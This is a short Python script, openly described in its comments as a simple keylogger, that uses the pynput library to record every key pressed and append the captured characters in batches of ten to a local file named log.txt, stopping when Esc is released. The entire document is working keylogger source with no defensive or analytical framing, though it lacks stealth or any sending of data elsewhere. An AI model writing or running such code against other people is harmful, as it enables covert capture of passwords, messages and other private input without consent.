
# This is a simple keylogger script that captures keystrokes and writes them to a log file.
import pynput.keyboard

count = 0

keys = []

# Function to handle key press events
# Use the global variables count and keys to keep track of the number of captured keys and the list of keys
def key_press(key):
    global count, keys
    keys.append(key)
    count += 1

    if count >= 10:
        count = 0
        write_file(keys)
        keys = []

# Function to write captured keys to a log file
# Open the log file in append mode and write the captured keys
def write_file(keys):
    with open("log.txt", "a") as f:
        for key in keys:
            k = str(key).replace("'", "")
            if k.find("space") > 0:
                f.write('\n')
            elif k.find("Key") == -1:
                f.write(k)

# Function to handle key release events
def key_release(key):
    print(key)
    if key == pynput.keyboard.Key.esc:
        return False

# Start the keylogger
with pynput.keyboard.Listener(on_press=key_press, on_release=key_release) as listener:
    listener.join()